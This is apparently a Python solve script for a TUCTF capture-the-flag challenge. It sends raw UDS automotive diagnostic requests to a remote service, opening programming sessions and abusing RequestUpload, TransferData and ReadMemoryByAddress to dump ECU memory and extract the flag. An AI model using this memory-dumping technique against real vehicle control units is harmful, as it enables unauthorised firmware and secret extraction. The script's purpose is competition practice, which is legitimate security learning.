#!/usr/bin/env python3
import socket, re, sys, time

HOST, PORT = "chal.tuctf.com", 30006
ADDR  = 0x00010000     # "nothing at all" lives here
SIZE  = 0x200          # how much to read; bump up if the flag is cut off
ALFID = 0x44           # addressAndLengthFormatIdentifier: 4-byte size | 4-byte addr

NRC = {0x10:"generalReject",0x11:"serviceNotSupported",0x12:"subFunctionNotSupported",
       0x13:"incorrectLength/Format",0x22:"conditionsNotCorrect",0x24:"requestSequenceError",
       0x31:"requestOutOfRange",0x33:"securityAccessDenied",0x35:"invalidKey",
       0x70:"uploadDownloadNotAccepted",0x7E:"subFuncNotSuppInSession",0x7F:"serviceNotSuppInSession"}

sock = socket.socket(); sock.settimeout(4)
sock.connect((HOST, PORT))

def rx(t=2.0):
    sock.settimeout(t); data=b""
    try:
        while True:
            chunk=sock.recv(4096)
            if not chunk: break
            data+=chunk
            if len(chunk)<4096: break
    except socket.timeout:
        pass
    return data

banner = rx(1.5)
if banner: print("[banner]", banner)

def uds(req, label=""):
    """Send a raw UDS PDU, print and return the response bytes."""
    print(f"\n-> {label:22} {req.hex(' ')}")
    sock.sendall(req)
    resp = rx()
    if not resp:
        print("<- (no response)"); return resp
    print(f"<- {resp.hex(' ')}")
    if resp and resp[0]==0x7F and len(resp)>=3:
        print(f"   NEGATIVE: service 0x{resp[1]:02x} -> {NRC.get(resp[2],hex(resp[2]))}")
    return resp

def find_flag(b):
    m = re.search(rb"TUCTF\{[^}]*\}", b)
    if m:
        print("\n========================================")
        print("FLAG:", m.group().decode())
        print("========================================")
        return True
    return False

# 1) Wake it up / open sessions (upload often needs a non-default session)
uds(b"\x3e\x00", "TesterPresent")
uds(b"\x10\x03", "Session: extended")
uds(b"\x10\x02", "Session: programming")

# 2) RequestUpload at 0x00010000
addr = ADDR.to_bytes(4,"big"); size = SIZE.to_bytes(4,"big")
r = uds(b"\x35\x00"+bytes([ALFID])+addr+size, "RequestUpload 0x10000")

# 3) If accepted (0x75), pull the data with TransferData until it stops
if r[:1]==b"\x75":
    blob=b""; bsc=1
    while True:
        tr = uds(bytes([0x36,bsc]), f"TransferData blk {bsc}")
        if tr[:1]!=b"\x76": break
        blob += tr[2:]
        if len(tr[2:])==0 or len(blob)>=SIZE: break
        bsc=(bsc+1)&0xFF; time.sleep(0.05)
    uds(b"\x37", "RequestTransferExit")
    print("\n[upload blob]", blob)
    find_flag(blob)
else:
    # Fallbacks: maybe the open "alternative" is ReadMemoryByAddress, or the
    # obvious RequestDownload is the one left unlocked.
    print("\n[*] Upload refused, trying ReadMemoryByAddress (0x23)")
    r2 = uds(b"\x23"+bytes([ALFID])+addr+size, "ReadMemoryByAddress")
    if r2[:1]==b"\x63": find_flag(r2[1:])

# Last resort: dump whatever flag string showed up anywhere
if banner: find_flag(banner)
sock.close()